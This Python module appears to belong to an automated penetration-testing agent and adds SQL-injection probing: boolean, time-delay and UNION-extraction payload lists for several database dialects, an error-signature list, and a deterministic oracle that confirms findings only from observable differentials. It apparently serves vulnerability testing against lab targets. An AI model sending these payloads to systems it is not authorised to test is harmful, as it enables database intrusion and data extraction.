"""SQL-injection probe families + a DETERMINISTIC differential oracle.

Why this exists: the agent sent zero SQL-injection payloads, so a database-backed hole (e.g. DVLA's T4) was
an automatic miss — you cannot capture what you never attempt. This adds the capability.

Confirmation philosophy (keeps zero false positives): a SQLi finding is confirmed ONLY by observable,
deterministic evidence —
  * a consistent **boolean** differential (a TRUE condition and a FALSE condition reliably produce different
    responses),
  * a reliable **time** delay (a sleep payload reliably delays the reply), or
  * an actual **extraction** (an attacker-chosen marker comes back in the reply).
A database **error string alone** ("SQL syntax error", "sqlite", ...) is a *lead*, never a confirmation — so
error-based signal does NOT pass the oracle. The oracle produces a verdict with `confirmed=True` only in the
cases above, so it plugs straight into `judge.is_confirmed_finding` (success AND confirmed) without weakening
the one-line zero-FP invariant.

The engine is pure: the caller injects `send` / `send_timed` (how to reach the target), so it is fully
unit-testable offline. Live wiring (reaching a real endpoint) belongs in the execution/MCP layer.
"""
from __future__ import annotations

from dataclasses import dataclass

# --- payload families (generic, target-agnostic) --------------------------------------------------------

# (true_condition, false_condition) appended after a value, closing a quoted string or a bare numeric context.
BOOLEAN_PAIRS: list[tuple[str, str]] = [
    ("' OR '1'='1", "' OR '1'='2"),
    ("' AND '1'='1", "' AND '1'='2"),
    ('" OR "1"="1', '" OR "1"="2'),
    (" OR 1=1-- ", " OR 1=2-- "),
    (") OR ('1'='1", ") OR ('1'='2"),
]

# (payload, expected_delay_seconds) across the common dialects (MySQL / MSSQL / Postgres).
TIME_PAYLOADS: list[tuple[str, int]] = [
    ("' OR SLEEP(3)-- ", 3),
    ("'; WAITFOR DELAY '0:0:3'-- ", 3),
    ("' OR pg_sleep(3)-- ", 3),
    ("' AND SLEEP(3)-- ", 3),
]

# UNION extraction: a recognisable marker is placed in the projected column; if it echoes back, we extracted.
UNION_PAYLOADS: list[str] = [
    "' UNION SELECT '{marker}'-- ",
    "' UNION SELECT '{marker}',NULL-- ",
    "' UNION SELECT NULL,'{marker}'-- ",
]

# Strings that mean "a DB error leaked" — a LEAD only, deliberately never enough to confirm on their own.
_ERROR_ONLY_SIGNS = (
    "sql syntax", "you have an error in your sql", "unclosed quotation", "quoted string not properly",
    "sqlite", "psql:", "odbc", "sqlstate", "ora-0", "mysql_fetch", "pg_query", "syntax error at or near",
)

_DEFAULT_MARKER = "s7qMrk42zz"


@dataclass
class SqliResult:
    """A deterministic SQLi verdict. `confirmed` is True ONLY on a real differential/extraction.

    Shaped so `judge.is_confirmed_finding` (success AND confirmed) accepts it unchanged.
    """
    confirmed: bool = False
    success: bool = False
    method: str = ""            # 'boolean' | 'time' | 'union' | ''
    evidence: str = ""
    error_signal: bool = False  # a DB error string was seen — a suspected lead, not a confirmation


def _norm(text: str | None) -> str:
    return " ".join((text or "").split()).lower()


def has_error_signal(text: str | None) -> bool:
    """True if the reply leaks a DB error. On its own this is a lead, not a confirmation."""
    low = _norm(text)
    return any(s in low for s in _ERROR_ONLY_SIGNS)


def boolean_oracle(send, baseline: str = "", pairs=BOOLEAN_PAIRS, repeats: int = 2) -> SqliResult:
    """`send(payload) -> reply_text`. Confirmed when a TRUE vs FALSE condition reliably differs across repeats.

    An app that returns the same thing (including the same error) for TRUE and FALSE is NOT confirmed.
    """
    for tcond, fcond in pairs:
        ok = True
        for _ in range(max(1, repeats)):
            t = _norm(send(baseline + tcond))
            f = _norm(send(baseline + fcond))
            if not (t and t != f):
                ok = False
                break
        if ok:
            return SqliResult(True, True, "boolean",
                              f"boolean differential: TRUE {tcond!r} != FALSE {fcond!r} reliably")
    return SqliResult()


def time_oracle(send_timed, baseline: str = "", payloads=TIME_PAYLOADS, margin: float = 0.6,
                repeats: int = 2) -> SqliResult:
    """`send_timed(payload) -> elapsed_seconds`. Confirmed when a sleep payload reliably adds ~delay."""
    base = min(send_timed(baseline) for _ in range(max(1, repeats)))
    for payload, delay in payloads:
        hits = [send_timed(baseline + payload) for _ in range(max(1, repeats))]
        if all(h >= base + delay * margin for h in hits):
            return SqliResult(True, True, "time",
                              f"time differential: {payload!r} reliably delayed the reply by ~{delay}s")
    return SqliResult()


def union_oracle(send, baseline: str = "", marker: str = _DEFAULT_MARKER, payloads=UNION_PAYLOADS) -> SqliResult:
    """`send(payload) -> reply_text`. Confirmed when the attacker-chosen marker is extracted into the reply."""
    for p in payloads:
        out = send(baseline + p.format(marker=marker))
        if marker in (out or ""):
            return SqliResult(True, True, "union",
                              f"extraction: attacker-chosen marker {marker!r} echoed back in the reply")
    return SqliResult()


def probe_sqli(send=None, send_timed=None, baseline: str = "", *, marker: str = _DEFAULT_MARKER) -> SqliResult:
    """Minimal direct probe: try boolean -> union -> time, return the first CONFIRMED result.

    If none confirms but an error string leaked, return an unconfirmed result flagged `error_signal` (a
    suspected lead the agent may escalate). `send(payload)->text`; `send_timed(payload)->seconds` (optional).
    """
    if send is not None:
        r = boolean_oracle(send, baseline)
        if r.confirmed:
            return r
        r = union_oracle(send, baseline, marker=marker)
        if r.confirmed:
            return r
    if send_timed is not None:
        r = time_oracle(send_timed, baseline)
        if r.confirmed:
            return r
    # nothing confirmed — surface an error-string lead if one showed up (never counts as a finding)
    if send is not None and has_error_signal(send(baseline + "'")):
        return SqliResult(False, False, "", "DB error string only — suspected lead, not confirmed",
                          error_signal=True)
    return SqliResult()
